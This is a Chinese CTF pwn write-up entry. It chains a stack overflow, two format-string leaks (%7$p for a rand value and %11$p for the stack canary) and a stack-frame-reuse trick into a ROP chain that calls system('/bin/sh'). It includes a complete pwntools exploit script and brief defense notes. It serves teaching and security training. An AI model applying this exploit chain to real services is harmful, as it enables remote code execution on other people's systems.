---
id: ctf-pwn-multi-stage-format-string-frame-reuse-canary-rop
title: 多函数接力 fmtstr+栈溢出：%7$p 泄 rand 值算 v4 溢出目标、同栈帧复用把下一函数 v1 写成 0x6666、%11$p 泄 canary 后 ROP 调 system
type: scenario
domain: ctf
path: ctf/pwn
technique: multi-stage-format-string-frame-reuse-canary-rop
tags:
- ctf
- pwn
- format-string
- stack-overflow
- canary
- rop
- stack-frame-reuse
- x86-64
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T12:43:10+08:00'
  notes: 已对照原文脚本与 5 张反编译截图核对：sub_4008F6/sub_400958/sub_400A00 的 buf/v1/v2/v4 偏移、0x2333、0x6666、%7/%11 与溢出链 0x1c/0x30 偏移、0x400c73/0x400A89 与原文脚本一致；无比赛名/题目名/URL/来源。
url: /docs/ctf/pwn/ctf-pwn-multi-stage-format-string-frame-reuse-canary-rop/
draft: false
kb_aliases:
- 多阶段格式化字符串栈溢出组合
- 同栈帧复用写下一函数局部变量
- '%7$p %11$p 泄露 canary'
- v4 = v0 + 0x1234 溢出
- fmtstr 与栈溢出接力 ROP
---

## 一句话结论

程序按顺序调用 5 个共用同一栈帧的函数：先用栈溢出满足 `v2==0x2333`；在带格式串的函数里 `%7$p` 泄出 `rand()` 初值算 `v4=v0+0x1234` 并溢出改 `v4`，同时顺手在 `rbp-0x24` 写下 `0x6666`（正好是下一函数的 `v1`）；下一函数 `read(0,&buf,5)` 后 `printf(&buf,&buf)` 用 `%11$p` 泄 canary 并通过 `v1==0x6666`；最后再次进入溢出函数，带 canary 与 ROP（`pop rdi; ret` → bss 中 `"/bin/sh"` → system）getshell。

## 原理

- **同栈帧复用**：main 顺序调用这些函数（调用深度相同），各函数局部变量落在相同 rbp 偏移。在函数 C 溢出写到 `rbp-0x24` 的 `0x6666`，函数 D 的 `int v1`（同在 `rbp-0x24`）即已满足 `v1==0x6666`，不必再靠输入设置。
- **函数 C（`sub_400958`）**：`v4=rand(); v0=v4; read(0,&buf,0xA8); v3=0; printf(&buf,&buf); read(0,&buf,0x34); if (v4 - 0x1234 != v0) exit(0);`
  - 第一读后 `v3=0` 把 buf 第 5 字节置 0（v3 在 rbp-0x3C，偏移 4），所以格式串最多 4 字符：发 `%7$p` 恰好 4 字节。64 位下可变参数从 `%6$p` 起算第一个栈位，`%7$p` 读到相邻栈上的 `v0`（rand 值）。
  - 第二读溢出 0x34 字节：`b"f"*0x1c + p32(0x6666) + b"f"*0x10 + p32(i)`。buf 在 rbp-0x40：偏移 0x1c → rbp-0x24（下一函数 v1 位置）；偏移 0x30 → `v4`，令 i = leak + 0x1234 即满足 `v4-0x1234 == v0`。
- **函数 D（`sub_400A00`）**：`read(0,&buf,5); v3=0; printf(&buf,&buf); if (v1 != 0x6666) exit(0);`。buf 在 rbp-0x20、v3 在 rbp-0x1B（偏移 5），`v3=0` 给 5 字节格式串补 NUL；发 `%11$p` 读出 canary；`v1` 已由上一溢出置 0x6666。
- **函数 B/E（`sub_4008F6`，第 2 次与第 5 次调用）**：`read(0,&buf,0x80); if (v2 != 0x2333) exit(0);`，buf 在 rbp-0x40、v2 在 rbp-0x10：`b"a"*0x30 + p16(0x2333)` 通过；canary 在 rbp-0x8（偏移 0x38）。
- **init 函数**：把输入写入 bss（`0x602040`），先填 `"/bin/sh\x00"` 留作 system 参数。
- **ROP**：canary 放回偏移 0x38，saved rbp 填 0，返回地址 0x400c73（pop rdi; ret 类 gadget）→ 0x602040（"/bin/sh"）→ 0x400A89（system 调用点）。gadget 语义按脚本的 ROP 链形状推断，题解未贴对应反汇编。

## 触发条件

- 多个顺序调用的函数共用同一栈帧，局部变量检查可被相邻函数的溢出改写；
- 存在 `printf(buf, buf)` 式格式化字符串（泄栈）与可覆盖返回地址的栈溢出；
- 有可写 bss 存 `/bin/sh` 与可调用 system。

## 利用步骤

1. 在 init 的输入处发送 `"/bin/sh\x00"` → 写入 bss 0x602040。
2. 函数 B：发 `b"f"*0x30 + p16(0x2333)` 通过 `v2 == 0x2333`。
3. 函数 C 第一读：发 `b"%7$p"`，收 `0x????????`（10 字符）得 v0；第二读：发 `b"f"*0x1c + p32(0x6666) + b"f"*0x10 + p32(v0 + 0x1234)`。
4. 函数 D：发 `b"%11$p"`，收 18 字符的 canary。
5. 函数 E（再次进入 `sub_4008F6`）：`b"a"*0x30 + p16(0x2333)` 后 `ljust(0x38, b"\x00")`，接 `p64(canary) + p64(0) + p64(0x400c73) + p64(0x602040) + p64(0x400A89)`。
6. 得到 shell 后读 flag。

## PoC

```python
from pwn import *
p = remote('host', port)
p.recvuntil("ID:")
d = 0x602040
p.sendline(b"/bin/sh\x00")
p.recvuntil("world.\n")
p.send(b"f"*0x30 + p16(0x2333))                 # 函数 B: v2 == 0x2333
p.recvuntil("man.\n")
p.send(b"%7$p")
i = int(p.recv(numb=10), 16) + 0x1234            # 泄 v0，算 v4 = v0 + 0x1234
p.recvuntil("it?\n")
p.send(b"f"*0x1c + p32(0x6666) + b"f"*0x10 + p32(i))
p.recvuntil("debts.\n")
p.send(b"%11$p")
canary = int(p.recv(numb=18), 16)
p.recvuntil("world.\n")
payload  = b"a"*0x30 + p16(0x2333)
payload  = payload.ljust(0x38, b"\x00")
payload += p64(canary) + p64(0)
payload += p64(0x400c73) + p64(d) + p64(0x400A89)
p.send(payload)
p.interactive()
```

## 变体与关联

- 同类 fmtstr+canary+ROP 组合见 `ctf-pwn-xor-hashed-format-string-canary-leak-static-stack-overflow-rop`（XOR 洗格式串、静态链接）与 `ctf-pwn-format-string-stack-secret-self-compare-auth-ret2libc`。
- 可复用点：(1) 64 位格式化字符串参数编号从 `%6$p`/`%7$p` 起，用 gdb 数栈确定；(2) 借同栈帧复用把“下一函数的局部变量”用当前函数的溢出提前写好；(3) `read(0,buf,5)` 后紧跟一个置零的变量（v3=0）给 5 字节格式串补 NUL。
- 无 bss 可写时，可用 ROP 把 rdi 指向栈上字符串。

## 检测与防御

- 检测：`printf(buf, ...)` 直接把输入当格式串；`read` 长度大于缓冲区；连续函数共享栈布局且依赖未初始化变量。
- 防御：`printf("%s", buf)`；`-fstack-protector-all`、`-D_FORTIFY_SOURCE`、PIE/ASLR；不要依赖栈帧复用上的未初始化局部变量。
